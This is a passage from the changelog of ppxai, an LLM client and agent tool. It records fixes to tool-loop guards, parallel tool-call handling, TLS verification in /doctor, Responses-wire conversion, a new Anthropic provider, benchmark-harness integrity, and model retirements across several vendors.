- **A discarded parallel tool call now says so in the log.** When a model's facts row says `parallel_tool_calls=False`, `chat_with_tools` keeps only the first native call — the one branch in that function that throws away model output, and until now the only one with no logging, sitting directly beside the `fallback_on_empty` branch that does log. The fifteen mis-pinned rows fixed in v1.19.2 had been losing calls there on every multi-call turn with nothing in `~/.ppxai/logs` to say so; the only symptom was a tool loop taking twice the round trips it needed. It now logs a warning naming the model, the call kept, the calls dropped, and the `parallel_tool_calls` row to change. Single-call turns stay silent (a warning that is always present is one nobody reads).
- **`/model info` no longer reports a floor value as built-in knowledge.** The label came from `is_unmeasured(model, provider_table)`, which answers "did a row match" — and `PerplexityProvider` seeds its gateway rows from `shipped_facts_for_model("openai/")` (and `anthropic/`, `google/`, `xai/`, `perplexity/`), which match nothing. The seed IS `UNMEASURED`: three fields are then set deliberately (`wire_protocol`, `tool_mode`, `max_tokens`) and the other **nine print as `(built-in)` for every model those five globs serve**, across four vendors. ADR 0012 Q0e requires the floor to be visible — "an operator should be told which of their models those are rather than discovering it when a tool call silently degrades" — which is precisely how this was found. **Reporting only:** resolution, the send path and `is_unmeasured` are untouched; a model with its own row in `SHIPPED_MODEL_FACTS` keeps `(built-in)` on every field, so a measured-serial value (`o3*`, `gemini-3.1-pro*`) is never relabelled as a guess.
- **The web_search tool's `perplexity_model` default now survives the 2026-09-27 Sonar retirement.** `web_search_perplexity` already resolves its wire per-model via `ModelFacts.wire_protocol` (ADR 0012 W3), but the code default was still the chat-wire id `sonar` — so anyone who never set `tools.web_search.perplexity_model` would have lost web_search on 09-27 with no config change of their own. The default is now `perplexity/sonar`, verified live on the Responses wire (2026-09-16); `ppxai-config.example.json` updated to match.
- **A stray `PydanticSerializationUnexpectedValue` warning on every Responses-wire web_search call is gone.** Perplexity's `search_results` output item isn't a type the openai SDK's `Response.output` union knows, so calling `response.model_dump()` to read it made pydantic re-validate the mismatch and print a warning to stderr on every live call. `_responses_answer_and_citations` now reads `response.output` directly (attribute access, no serialization) instead of dumping the whole typed response to a dict.
- **`/doctor`'s endpoint probe bypassed the outbound TLS resolver.** Every other outbound client obtains its verification setting from `config.tls.tls_verify()` (the v1.19.1 additive-CA resolver honouring `SSL_VERIFY` / `SSL_CERT_FILE` / `network.ssl.*`); `_probe_provider_endpoint`'s `httpx.Client` passed no `verify=` at all, so `/doctor` reported `CERTIFICATE_VERIFY_FAILED` for a corporate-CA endpoint the providers themselves reached fine (measured 2026-09-16). The probe now passes `verify=tls_verify()`.
- **`/doctor`'s facts scan (ADR 0012) could report on the wrong config file.** `_format_facts_section` and the `facts_config` helpers it calls (`migration_plan`, `misplaced_fields_in_config`, `wrong_typed_fields_in_config`, `incomplete_blocks_in_config`) took no config argument and always walked whichever config the process had loaded globally — independent of the file `audit_user_config` actually audited. Observed 2026-09-16: the facts section listed providers from a different `ppxai-config.json` than the one named in the audit header. Each helper now accepts an optional `config_data` dict, and `handle_doctor` threads through the same raw config the ADR 0010 migration scan already reads, so both sections describe the one file `/doctor` names.
- **The shipped facts row for the 27B-FP8 Qwen line now covers Qwen3.8.** The codeai and in-cluster deployments were upgraded in place to `Qwen/Qwen3.8-27B-FP8{,-agent}` (the 3.6 ids stay served as aliases). The shipped glob was `Qwen/Qwen3.[56]-27B-FP8*`, so a config naming the real 3.8 id landed on the UNMEASURED floor — prompt-based tools, no vision — while the alias id kept native tools. The glob is now `3.[568]`; the row is inherited from 3.5/3.6 (same family, parser and endpoint) pending a 3.8 benchmark run, and the vision/native test pins both 3.8 ids.
- **The context-window badge overshot 100% in tool loops** — 350% and 410% observed live (2026-09-16) where the model was really at 26% and 41%. `chat_with_tools` sums every iteration's usage into `accumulated_usage` for billing (correct — each iteration is a real, billable provider call), then called `session.update_usage(accumulated_usage, ...)` once at the end; `_sync_usage_to_state` treated that iteration-summed delta as "tokens currently in `session.messages`", over-claiming by a factor of N for an N-iteration loop. `update_usage()` gains a `context_tokens` keyword — the tool loop now passes the LAST request's own `prompt_tokens + completion_tokens` there, and `_sync_usage_to_state` uses it as the context baseline when present. Session/cost totals are unaffected; only the context badge's baseline changes. The plain (non-tool-loop) chat path is untouched — it never passes `context_tokens`, so it keeps the pre-existing single-request delta behavior.
- **Tool-loop detection now catches paraphrased repeats, not just byte-identical streaks.** `is_tool_loop_detected` used to count only a *trailing streak* of byte-identical arguments; a live incident (2026-09-22, web client) ran `web_search` 15 times in 113 seconds hunting one IMDb image id, four of the queries byte-identical but interleaved with ten paraphrases, so a streak of 3 never formed and "Loop detected" logged zero times. The guard now counts successful occurrences of `(tool, args)` anywhere in the turn — the old streak rule is deleted outright rather than kept alongside it, since a streak of N is also N occurrences and could never fire first. A second, argument-independent per-turn call budget (`tools.agent.tool_call_budgets`, default `{"web_search": 10, "fetch_url": 10}`, merged over the shipped default so raising one tool's cap doesn't uncap the others; absent or 0 = unlimited; nothing else is capped) catches the paraphrase case exact-match matching structurally cannot see — sized from tau-bench's published trajectories (1,960 real runs scanned locally: one tool called once in 83.6% of turns, five-or-fewer in 99.3%, but 32 of the 76 turns that called one tool six-plus times succeeded). Failed calls count toward neither guard, so a retry after a transient failure isn't punished — that stays the zombie breaker's job. Each guard's refusal carries its own message (a budget trip no longer says "same args", which would teach the model to rephrase — the exact behavior that caused the incident), and a second attempt at an already-exhausted tool withdraws tools for the rest of the turn and forces a synthesis pass. `GET /tools/status` and `GET /agent/config` both gain a `tool_call_budgets` key in their response body, additively; `POST /v1/oneshot` is unchanged.
- **A `/task` run's `events.jsonl` now records degraded turns.** A `turn_degraded` record is written for each tool-guard degradation (budget exhausted, tools withdrawn, repeat loop) and a `turn_end` record per turn carrying `degraded`/`degradation_reasons`. Previously the runner persisted only tool calls, so a degraded turn looked complete in the audit file. Additive; existing records and the run's own `agent_run_complete`/`agent_run_error` are unchanged. A missing `turn_end` means the turn's outcome is unknown.
- **Every tool-loop exit now ends with a run terminal.** Three `chat_with_tools` exits (prompt-based fallback provider error, retry-synthesis provider error, tool interrupt) returned without `AGENT_RUN_ERROR`; they now emit it, and the `/task` runner waits for it before failing the run (same FAILED status and message; no tool runs after an error). `agent_runs.CATEGORIES` now declares `filesystem`, which `path_denied` records already used. The web and VSCode task views render `turn_degraded` and `turn_end`, showing an unreported outcome as unknown, never clean.
- **A tool loop that hits its iteration cap now answers instead of giving up** (debt Item 80). The cap used to end the turn on a canned *"[Tool iterations limit reached. Please try again with a simpler query.]"*, throwing away everything the loop gathered. That was the only outcome for a loop neither guard can see: two tools alternating with fresh arguments every call (`read_file`, `list_directory`, `read_file`, …). After the last tool iteration, one extra pass now runs with tools withdrawn, and its answer ends the turn. The cap is a new degradation reason, `ToolGuardReason.ITERATION_CAP` (`"iteration_cap"`); the turn's `AGENT_RUN_COMPLETE` carries it in `degradation_reasons` and still sets `max_iterations_reached: true`. A `/task` audit file gets a `turn_degraded` record for it like any other guard, with `call_pattern` stored as JSON (the audit clamp now recurses into dicts instead of storing a truncated repr). At ~70% of the cap (models with a cap of 5 or more), the model gets one "converge" notice: an INFO event with `metadata.notice = "iteration_warning"`. It is a nudge, not a degradation, and refuses nothing. The cap, the notice, both guards and the zombie breaker now log the turn's **call pattern**: its shape (`cycle`, `streak`, `repeated_args`, `mixed`), the repeating tool cycle if any, per-tool call and distinct-argument counts, and the last 12 tool names. The pattern is also in the cap and notice metadata as `call_pattern`. The log lines need `/debug-log on`; the metadata does not. A detector that refuses the alternating shape is still not built: legitimate exploration looks the same. The logged pattern is the evidence a future one would be designed from.
- **Attachments work on Responses-wire models.** Perplexity's `perplexity/sonar`, gpt-5.6-terra, gpt-5.3-codex and gpt-5-pro all rejected any attachment turn with `invalid type "text"`: the Responses handler passed chat-completions content parts through unchanged, and `/v1/responses` accepts only its own part types. `text` is now sent as `input_text` (`output_text` for assistant turns), `image_url` as `input_image`, and `file` as `input_file`. Found by the 2026-09-26 VSCode smoke run.
- **Tools on with `perplexity/sonar` no longer fails every turn.** Perplexity's `/v1/responses` rejects `search_files`, `web_search` and `fetch_url` as reserved custom function names (measured 2026-09-26 by probing the whole tool set), so a tools-on turn, and any `/task` grant naming one of the three, failed before the model answered. That is the only Sonar id left after the 09-27 retirement. A provider can now declare `reserved_function_names`. The Responses handler sends those tools as `ppxai_<name>`, in the tool definitions, the tool hint and the history's function calls, and maps the name back when the model calls one. The tool registry, grants, consent and logs keep the real names. `PerplexityProvider` declares the three measured names; no other provider declares any.

## [1.19.2] - 2026-09-14

Branch: `feature/gemini-v1.19.2`. Gemini fleet refresh, plus the fixes from a live Windows web-UI trial of gemini-3.8-flash (2026-09-13). `/v1/oneshot` is untouched.

### Fixed
- **Responses-wire tool loops were entirely broken.** `convert_messages` emitted the chat-completions shape (`role: tool`, `assistant.tool_calls`) on the OpenAI Responses wire, so every tool round trip on gpt-5.6-terra / gpt-5.3-codex / gpt-5-pro answered `400 Unknown parameter: 'input[N].tool_calls'`. It now emits `function_call` / `function_call_output` items; verified end-to-end against the live API. The old unit test had encoded the bug.
- **A model or provider switch during a streaming response is refused.** Switching mid-tool-loop stripped the in-flight assistant turn from under the loop, and Gemini answered 400 on its turn-ordering rule 1.2 s later. `set_model(reset_context=True)` and `set_provider` now raise `ModelSwitchInFlightError` before mutating anything: `/model` and `/provider` return an error result, `POST /models` and `POST /providers` answer **409**, the Textual TUI shows a warning toast, the web dropdown reverts, and the VSCode client surfaces the server's reason. Wait for the response to finish, or stop it, then switch. The `reset_context=False` callers (session restore, the chat request's own `model` field, the coding-mode toggle) are unaffected.
- **Unhandled route errors now reach ppxai's own log.** An exception escaping a route went to uvicorn's stderr only; `~/.ppxai/logs` showed the request line and then nothing, which is why the `/preview` 500 below had to be diagnosed from the browser console. `log_unhandled_route_error` writes the traceback to the server log and answers a generic JSON 500 (`error: internal_error`) that points at `/debug-log on`; the exception text stays off the wire.
- **`/preview` answered "Internal Server Error" on Windows.** The iframe URL was built from a backslash path against a forward-slash working dir, so the prefix never matched and the whole path was percent-encoded. Both sides are normalised now.
- **The usage log silently lost events on Windows.** Concurrent appends were seek-then-write (the CRT's `O_APPEND`); 29–79 of 200 writes vanished with `skipped_lines == 0`. Appends are serialised behind a lock.
- **Tool calls were being discarded on 15 shipped fact rows.** `parallel_tool_calls` was still at the conservative default, so `chat.py` executed one call per turn and dropped the rest. Every flip was measured live (each family with a control): the Gemini 3.x Flash line, Gemma 4, the GPT-5/4.1/4o lines, `gpt-5.3-codex*` and `gpt-5-pro*` on the Responses wire. `gemini-3.1-pro*` (malformed on 2 of 3 parallel attempts) and `o3*` / `o3-mini*` (genuinely serial) stay `False` behind dedicated guard tests. Perplexity's `sonar` only tool-calls on `/v1/responses`; its example-config facts block is now complete (ADR 0012 Q0d).

### Added
- Fact rows for **gemini-3.8-flash\***, **gemini-3.7-flash\***, **gemini-3.6-flash\*** — tier inherited from the 3.5 line, not benchmarked; documented as such.

## [1.19.1] - 2026-09-10

Branch: `bugfix/v1.19.1`. Opening theme: **tool-loop transcript integrity** — stop malformed assistant turns (orphan `assistant.tool_calls` and empty-content assistants) from eating user prompts and from reaching strict providers. Surfaced by a live VSCode tools-enabled trial (2026-07-12) whose chats 400'd repeatedly and whose prompts then silently vanished. The branch then grew two accepted ADRs: **ADR 0011** (command taxonomy — `/auto` · `/run` · `/task`) and **ADR 0009** (task execution profiles + oneshot enrichment).

> ⚠️ **Breaking: slash-command renames, no aliases** (ADR 0011). The **API surface is untouched** — `/v1/oneshot` and `/v1/agent/*` keep their exact paths and response shapes; only slash-command muscle memory changes. `/v1/oneshot` remains byte-identical for ppxai-sre and other v1 consumers.

> ⚠️ **Breaking: `ppxai-config.json` tier keys moved, no dual-read** (ADR 0010). Six `tools.agent.*` keys moved to the `execution.*` axis. A config left at the old paths is **silently ignored** and those settings revert to their defaults — run **`/doctor`**, which prints the exact old→new mapping for anything still stale. `/v1/oneshot` and `/v1/agent/*` are **config-consuming, not config-shaped**: no request or response changes.

### Added — Anthropic provider (Claude), opt-in via the `[anthropic]` extra — ⚠️ UNTESTED AGAINST THE LIVE API

> ⚠️ **This provider has never made a real API call.** Every test shapes a
> request or reads a response object; the Anthropic SDK is never invoked, and
> no `ANTHROPIC_API_KEY` was present on the machine it was written on. It is
> verified against a reading of the SDK surface and the published docs, not
> against Anthropic's observed behaviour.
>
> Treat it as **unproven, not broken**: it is inert unless you install the
> `[anthropic]` extra AND configure the provider, so it cannot affect an
> existing install. But if you are the first to point it at a real key,
> expect to find bugs, and please report them.
>
> The three places most likely to be wrong, in order:
> 1. **Stream event shapes** — the handler matches `content_block_delta` with
>    `text_delta` / `thinking_delta` deltas. If the SDK emits different type
>    names, text and reasoning stream as nothing.
> 2. **Cache token reporting** — top-level `cache_control` is assumed to
>    produce `cache_creation_input_tokens` / `cache_read_input_tokens` in
>    `usage`. If it does not, `/cost` under-reports the cached portion.
> 3. **Structured outputs** — `response_format` is placed inside
>    `output_config.format` on `oneshot`. If the API wants it elsewhere,
>    schema-pinned oneshot calls 400.

Claude is a first-class provider, not an OpenAI-compatible endpoint.
`/explain`, `/test`, `/docs`, `/auto`, `/task` and `/v1/oneshot` are all
wired to it with the same UX as the other providers.

```bash
uv sync --extra anthropic
export ANTHROPIC_API_KEY=sk-ant-...
```

This is the fourth **wire**, not a dialect: `ModelFacts.wire_protocol` has
reserved `"messages"` since ADR 0012 and now has a handler. The provider owns
the account (key, models, prices, error classification); the handler owns the
format. Going through the OpenAI-compatible shim instead would have cost
adaptive thinking, `effort`, prompt caching, and structured refusals.

- **Thinking is configured, never prompted.** `budget_tokens` is a 400 on
  every model this targets; ppxai sends adaptive thinking with
  `display: "summarized"` so the reasoning pane isn't blank.
- **Sampling params are dropped, not forwarded** — `temperature`/`top_p`/
  `top_k` are rejected on this wire, and a config written for another
  provider must not make every Claude request fail.
- **Cache-aware costs.** Input is billed in three classes; `/cost` prices
  them separately rather than charging cache reads at the full input rate.
- **Refusals are a 200.** Surfaced as an `ERROR` event and a `refusal` key on
  `/v1/oneshot`, never as an empty completion.
- **No OAuth credential reuse** (ROADMAP Phase 2, deliberately unimplemented)
  and **no server-side refusal fallbacks** — both change what the operator is
  billed for or agrees to, so neither is ppxai's default to make. See
  [docs/ANTHROPIC-PROVIDER.md](docs/ANTHROPIC-PROVIDER.md).

Shipped prices are a snapshot and say so in the config; verify before
trusting `/cost`.

### Fixed — `/auto` returned 500 over `POST /command/auto`

`/auto` ran its agent loop with a bare `asyncio.run()`. The server's command
route is an `async def` that calls the handler directly from the running
event loop, so the call raised `RuntimeError: asyncio.run() cannot be called
from a running event loop` — web and VSCode got a **500**, not degraded
output. The Rich TUI was unaffected (no loop running), which is why it
survived this long. Guarded with the same `is_event_loop_running()` +
threadpool pattern the coding commands already used.

`/auto` also now reports **"running without checkpoints"** in its result
rather than only on the server's stdout. Without a git repo the run creates
no checkpoint and `/undo` cannot revert it; previously only the Rich TUI was
told.

### Added — `/cost` now counts every tier, not just the interactive one (ADR 0008)

`usage.json`'s only writer was reachable from interactive paths, so every
`/v1/oneshot` and `/v1/agent/task` token your provider billed you for was
**absent from `/cost`**. The number under-reported in the "cheaper than
reality" direction, and did so silently, precisely when background runs were
active.

A new append-only sink (`~/.ppxai/usage/usage-events.jsonl`) now receives an
event from every token-spending path, tagged by tier, provider, model, owner
and run. `/cost` shows the background tiers alongside the interactive total
and reports an all-tier figure.

- **No config, no migration, nothing to turn on.** The log starts empty and
  fills as you use ppxai; pre-existing `usage.json` history is untouched and
  still forms the base of the report.
- **Existing `/cost` fields keep their meaning.** `estimated_cost` remains
  the interactive number; the all-tier figures are new keys
  (`all_tier_cost`, `by_tier`, `background_cost`), so clients reading the
  old fields do not silently change meaning.
- **Best-effort by contract.** A failed usage write is logged and dropped,
  never raised — accounting must not fail a chat turn or kill a running
  agent. Do not treat the log as an audit trail.
- KV-cache contention on self-hosted endpoints stays **acknowledged, not
  modelled** (ADR 0008 Gap #2, unchanged).

### Fixed — a project-local `ppxai-config.json` is read-only

Reads and writes now resolve differently, on purpose:

| | resolution |
|---|---|
| read | `PPXAI_CONFIG_FILE` → `./ppxai-config.json` → `~/.ppxai/ppxai-config.json` |
| **write** | `PPXAI_CONFIG_FILE` → `~/.ppxai/ppxai-config.json` |

`set_tui_config` — the only whole-config writer, reached from `/debug-log`,
`/theme` and `POST /config/debug-log` — persisted through
`find_config_file()`, which prefers a project-local config. So toggling a
setting from inside any checkout that ships a `ppxai-config.json` **rewrote
that project's checked-in file**. ppxai did it to itself on every test run:
the route smoke suite POSTs a body to every endpoint to prove none of them
500, `/debug-log` persists, and pytest's cwd is the repo root. Nothing
failed — the rewrite was an encoding round-trip — so it survived as long as
anyone was willing to type `git checkout --`.

Writes go through the new `loader.find_writable_config_file()`, which drops
`./ppxai-config.json` from the search order. `PPXAI_CONFIG_FILE` stays
writable: pointing it at a file is an explicit act by whoever set it.

**One consequence, warned about rather than hidden.** Reads take the FIRST
config found and do not merge, so under a project config a persisted setting
applies to the running session and is shadowed on the next start.
`set_tui_config` logs a warning naming both paths. Making that case persist
means layering user preferences over a project config at read time — a
feature, not a bug fix, and deliberately not in this change.

Fenced by `tests/test_config_write_target.py` (7 tests), mutation-verified:
reverting the write path to `find_config_file()` fails 4 of them.

### Fixed — the engine no longer resolves config through the server layer

`engine/task_authorizer.py` read `execution.task.*`, `get_default_model`,
`get_execution_default_subagent` and provider validation by looking
`ppxai.server.routes.agent_v1` up in `sys.modules` and preferring **that
module's** bindings, falling back to the config source only when the server was
not imported. Two consequences:

- **Layering inversion.** An engine module reached into the server layer at
  runtime, contradicting its own header ("imports only `config/*` and
  `engine/*`"), and returned different answers for the same call depending on
  whether the server happened to be imported. A TUI (`ppxai`, `ppxaide`) and an
  HTTP request could therefore be admitted under different configuration.
- **Dead imports kept alive as patch targets.** `agent_v1` imported
  `get_default_model`, `get_execution_default_subagent` and `get_tool_config`
  and **never called any of them** — they existed only so tests could patch
  them and the engine would pick them up through `sys.modules`.

The root cause is that `from x import f` creates a *per-module binding*, so the
same getter existed three times over (`task_authorizer`, `task_runner`,
`agent_v1`) and patching one left the others on real config. Every such read now
goes through the **defining module** (`_execution_config.get_execution_task_config()`),
which makes `ppxai.config.execution` the single patch point for all readers. The
route's `_validate_provider_or_400` became a thin HTTP wrapper over
`task_authorizer.validate_provider_or_error`, so provider validation has one
implementation instead of two that could drift.

No behavior change for a correctly-configured deployment; the fix removes a
class of silent divergence between the HTTP and in-process tiers. Pinned by
`tests/test_task_authorization_parity.py::TestOneBindingOnePatchPoint`, which
fails if any `ppxai/engine/**` module names `ppxai.server.*` at runtime or if any
of the four getters reappears as a module attribute.

### Fixed — config errors in the `/task` backend are logged, not silent

`engine/task_backend.py` swallowed `execution.collect` read failures at three
sites with no diagnostic, so a malformed config was indistinguishable from an
operator who had chosen the default. The broad `except` is deliberate — the
fallback is the shipped default, and a config typo must not eat a completed
run's result — but it is now **broad and logged** (`logger.debug(...,
exc_info=True)`) rather than broad and silent.

`InProcessTaskBackend.resume` also caught bare `Exception` around its tier gate
and reported `str(exc)` as the refusal reason, which turned any genuine defect
inside the gate into a polite "tier disabled" message. It now catches only
`TaskAuthorizationError`.

### Changed — OpenAI default is now `gpt-5.6-terra` (fresh installs)

> ⚠️ **Default change.** `ppxai-config.example.json` sets both
> `default_model` and `coding_model` for the `openai` provider to
> **`gpt-5.6-terra`** (was `gpt-5.4`). **Existing configs are untouched** —
> this is what a *fresh* install gets. `gpt-5.5` and `gpt-5.5-pro` remain
> configured and supported; nothing is removed.

**The case is price, not quality.** Benchmarked 2026-08-31 (debt Item 55),
three clean full-suite runs each, both models on their own shipped wire:

| | median | runs | spread |
|---|---|---|---|
| `gpt-5.6-terra` | 91.5 | 96.0 / 91.5 / 88.1 | 7.9 |
| `gpt-5.5` | 88.3 | 90.6 / 88.3 / 87.1 | 3.5 |

Terra's median is +3.2 — but its own run-to-run spread (7.9) is **larger
than the difference**, the ranges overlap, and an exact permutation test on
the 3v3 split gives **p=0.15**. That is **parity, not superiority**, and it
is stated that way deliberately: the reason to switch is **$2/$12 per MTok,
about 40% of gpt-5.5's price**, at no measurable quality cost. Full data in
`benchmarks/tuning/openai-5.6-terra-vs-5.5.json`.

> ⚠️ **The 5.6 line REQUIRES `wire_protocol: "responses"` when tools are
> enabled.** All three 5.6 models (`sol`, `terra`, `luna`) return **HTTP 400
> on a tools array alone** over `/v1/chat/completions` — with *no*
> `reasoning_effort` in the request. A widely-repeated community report
> blamed a tools **+** `reasoning_effort` interaction on `sol` only; both
> halves are wrong in the direction that matters. OpenAI's own error names
> two remedies, and both were verified to produce a real tool call:
> `reasoning_effort: "none"` (works, but disables the reasoning these models
> are sold for) or the Responses wire (works, reasoning retained). ppxai
> already speaks Responses (ADR 0012 W2), so the shipped row states
> `wire_protocol: "responses"` and this is table data, not new code. Matrix
> in `benchmarks/tuning/openai-5.6-tools-hazard.json`; reproduce with
> `scripts/probe-openai-56-tools.py`.

Both benchmark numbers post-date the harness fixes in the same branch —
before those, infrastructure 400s scored as quality and the recorded
tool-calling method reported the *request* rather than the *outcome*, so
this comparison could not have been made honestly.

### Notice — Perplexity Sonar chat-completions endpoint retires 2026-09-27

Web-verified 2026-08-30 (Perplexity forum + changelog): the legacy Sonar
chat-completions endpoint — the wire the `perplexity` provider and the
premium `web_search` backend use — is retired by Perplexity on
**2026-09-27**. Migration to the Agent API (OpenAI Responses shape, already
implemented in ppxai for OpenAI Codex models) is planned and sequenced in
`docs/plan-adr-0012-implementation.md` (W0–W3, target 2026-09-20).

### Fixed — Perplexity tool calling, and the per-model capability framework

`/task` on Perplexity never called its granted tools — it refused,
confabulated a tool result, or answered from an unrelated web page (debt
Item 43). The cause was ours: `native_tool_calling` was a per-PROVIDER
constant hardcoded `False`, true when written and false since Perplexity
shipped tool calling. Measured live: **`sonar-pro` and
`sonar-reasoning-pro` emit real `tool_calls`**; `sonar` and
`sonar-deep-research` return HTTP 400.

Fixing it surfaced a **separate live bug**: `get_capabilities_for_model()`
existed but no provider *send path* consulted it — all four read the
static `self.capabilities`. So `o4-mini`, which the OpenAI provider marks
prompt-based on its own benchmark evidence (10.9% vs 62.5%), was sent
native tools regardless. All four sites now consult the hook.

Capability is therefore per-model across every provider, resolved
narrowest-first:

    1. config  providers.<p>.models.<m>.capabilities   (per model)
    2. code    provider per-model table                (per model)
    3. config  providers.<p>.capabilities              (per provider)
    4. code    default_capabilities                    (per provider)

Specificity outranks authorship deliberately: a provider-wide config line
must not cancel a shipped per-model table.

Also: a tool-carrying run targeting a model that cannot call tools is now
**refused at admission** rather than falling back to prompt-based calling,
because that fallback is what produced the confabulated results.

**`sonar-deep-research` is removed from the shipped model catalog.** It
uses Perplexity's Jobs API, not chat completions, so it was never usable
on the endpoint ppxai calls.

### Fixed — the benchmark harness scored infrastructure failures as quality

Three defects, all found while sizing a Terra-vs-5.5 comparison that the
harness could not honestly have answered.

**Infrastructure failures were scored as quality.** 34 historical runs sit at
exactly `0`, `8.1` or `10.9` — three discrete floors, not a distribution —
and identical models spread up to **89 points** across repeat runs. Those are
400s and timeouts wearing a score. API refusals are now classified, a
contaminated run prints a loud banner, and `metadata.is_clean_run` is
persisted so a later comparison can exclude them.

**The `auto` tool-calling branch had been dead since the ADR 0012 fact-system
change.** It read two members that change deleted, and both lookups degraded
silently — so `auto` resolved `prompt_based` for *every* model regardless of
capability. Every benchmark run in that window measured prompt-based tool
calling.

**Recorded metadata reported the request, not the outcome.** A run recorded
`method=native` while the provider actually used prompt-based, because the
runner calls `provider.chat()` directly and the provider gates its tools
array on the model's facts, which the CLI flag never reaches. Two runs
labelled `native` could have exercised different code paths, making
historical comparisons unfalsifiable. It now records
`prompt_based(requested:native)` when they disagree.

`benchmarks/` is excluded from both graphify and the test suite, so nothing
guarded it. `tests/test_benchmark_harness_integrity.py` adds 28 offline tests
covering exactly these three defect classes.

### Fixed — the Gemini 2.5 line is retired ahead of its 2026-10-16 sunset

Google sunsets the Gemini 2.5 line from **2026-10-16** (earliest). Three
things pointed at it and are now moved:

- **`/doctor`'s deprecation rows** carried dates that had already PASSED
  (2026-06-17, 2026-07-22) while the models were verifiably live — telling
  users a model died two months ago when it had not. Corrected to the real
  sunset date. `gemini-2.5-flash`'s replacement moves from
  `gemini-3-flash-preview` to **`gemini-3.6-flash`**: GA beats a preview for
  a hint users act on, and it was smoke-tested live (generateContent +
  `google_search`, grounding returned) before the swap.
- **`tools.web_search.gemini_model`** defaulted to `gemini-2.5-flash` **in
  code**, so the web_search fallback backend would have died on sunset for
  everyone who never set the key. Now `gemini-3.6-flash`.
- **`install.sh` / `install.ps1`** defaulted fresh installs to
  `gemini-2.5-flash` / `gemini-2.5-pro`; now `gemini-3.5-flash` /
  `gemini-3.1-pro-preview`, with prices taken from the reviewed example
  config rather than invented.

A code default outlives every user's config, so it is now fenced against the
deprecation *table* rather than a literal — the check fails for the next such
default too, not only this one.

`google-genai` moves `2.11.0` → `2.20.0` (pin widened to Google's
recommended `<3.0.0`) in its own commit, gated on the `thought_signature`
chain-rule tests. The 2.12→2.20 changelog was reviewed rather than bumped
blind: no breaking changes, and the deprecation warnings cover Imagen and
Live-API surfaces ppxai does not import.

### Fixed — four dead NVIDIA models were shipping in the example config

The 2026-08-31 catalog sweep found `qwen/qwen3.5-122b-a10b` — the shipped
NVIDIA **default and coding model** — answering `HTTP 410 Gone`, along with
three siblings. Every fresh install using NVIDIA pointed at a retired model.

| model | end of life | now |
|---|---|---|
| `qwen/qwen3.5-122b-a10b` | 2026-07-20 | dropped — the whole qwen family left NIM |
| `qwen/qwen3-next-80b-a3b-instruct` | 2026-07-27 | dropped |
| `deepseek-ai/deepseek-v4-pro` | 2026-08-07 | **renamed** `…-pro-0813` |
| `deepseek-ai/deepseek-v4-flash` | 2026-08-07 | **renamed** `…-flash-0731` |

The deepseek pair was not withdrawn — NVIDIA moved to date-suffixed ids, and
the suffixed forms answer 200. Defaults move to `moonshotai/kimi-k3`
(verified live), and all four ids gain `/doctor` deprecation rows carrying
the EOL date from the 410 body.

The default first landed as `moonshotai/kimi-k2.6` and was corrected the same
day: that id is present in NIM's `/models` listing but returns HTTP 404
`"Not found for account"` when called. Being listed is not being entitled —
the same asymmetry this entry documents, in the opposite direction.

**Also fixed: `/doctor` was migrating users from one dead model to another.**
Four *existing* deprecation rows named `deepseek-v4-pro` or
`qwen3-next-80b-a3b-instruct` as their replacement, and the "recommended new
models" list recommended a model that had been dead for six weeks. A
replacement is a claim that a model is alive, and claims decay — those are
re-verified now.

Two of the four died **before** the previous sweep (2026-07-11) and it missed
them, because that sweep read each provider's `/models` listing and a retired
NIM model simply vanishes from the listing. Absence is invisible when you are
reading a list of what is present; calling the endpoint returns the 410 and
its date. The sweep method in debt Item 38 is corrected accordingly.

### Changed — `ModelFacts` is the source of truth; profiles are seed data

Follow-on to ADR 0012. `supports_vision()` — the last behaviour-bearing
reader of the old `ModelProfile` table — now reads `ModelFacts`, so vision
has one source. Verified behaviour-preserving across all 65 built-in globs
before the switch: the two agreed everywhere, as they must, since one is the
other's seed.

`BaseProvider.get_model_profile()` is **deleted**. It had zero callers
outside docstring mentions — dead API keeping a retiring vocabulary
reachable.

`BUILTIN_PROFILES` stays for now, as the 65-row seed table. Re-authoring
those rows as native `ModelFacts` literals is a data migration whose diff
should not be mixed with a behaviour change; the fence that makes it safe
whenever it happens is in place — every profile row must flatten to its facts
row, field for field, with the mapping written out rather than inferred.

### ⚠ Breaking — Perplexity's shipped default moves to `perplexity/sonar`

**Perplexity retires the Sonar chat-completions endpoint on 2026-09-27.**
ppxai's shipped defaults now point at the wire that survives.

Measured live 2026-08-31, twice (probe + a plain SDK call), against
`https://api.perplexity.ai/v1/responses`:

| Model | Chat wire (retires 09-27) | Responses wire |
|---|---|---|
| `sonar` | served, **no** tool calling | **`perplexity/sonar`** — served, native tools |
| `sonar-pro` | served, native tools | **400 "not supported"** |
| `sonar-reasoning-pro` | served, native tools | **400 "not supported"** |

So `sonar` has a successor and the pro models, today, do not — in either bare
or namespaced form. `default_model` and `coding_model` therefore move to
**`perplexity/sonar`** in the example config, both install scripts and the
VSCode bootstrap; `CODING_MODEL` and `RECOMMENDED_DEFAULTS["perplexity"]`
follow.

**If you use `sonar-pro`**, nothing breaks today and `/doctor` now tells you
what happens on 09-27: all three bare ids carry a deprecation row pointing at
`perplexity/sonar`. That successor is the *lighter* model — the honest hint,
because naming a replacement that 400s would send you to a second failure.
Re-check before the date; if Perplexity ships the pro line on the Responses
wire, the rows change.

`base_url` **stays** `https://api.perplexity.ai`. An earlier plan item said to
append `/v1`; that is now wrong — the provider derives the Responses root
per-wire, and hardcoding `/v1` would break the chat wire, which the pro
models still need.

### Changed (ADR 0012 W4) — every wire is a handler; the validator covers all three

**Closes debt Item 62, both halves.**

`assert_wire_blocks_clean` (ADR 0006's wire-format sentinel) had exactly
**one** call site — inside `BaseProvider._convert_messages`, the
chat-completions emitter — so two of three wires reached the network
unchecked. It now runs inside each handler's converter: **3 of 3**. The fence
parametrises over the handler *registry* rather than a hand-written list, so
a fourth wire that forgets it fails on the day it is written.

`GeminiProvider._convert_messages` is **deleted**, not narrowed. It returned
a `tuple` against a base annotated `-> List[Dict[str, Any]]` — a Liskov
violation the type checker could not see, because the base's annotation was
one wire's shape imposed on all of them. Each wire now owns its converter
with its own honest return type. `BaseProvider._convert_messages` survives as
a delegation to the chat-completions handler, since most providers speak that
wire, but it is no longer one protocol's emitter installed as everyone's
default.

The extracted Gemini converter was diffed byte-for-byte against the original
across all four role paths before the override was removed; the
pairing-by-function-name hazard that makes that wire unshareable has its own
tests.

**Simplification:** providers −318 lines net (`openai_native` −351, `gemini`
−168), twelve methods verified absent from their original files. The `wire/`
package adds 983, so the honest overall figure is **+665** — this arc bought
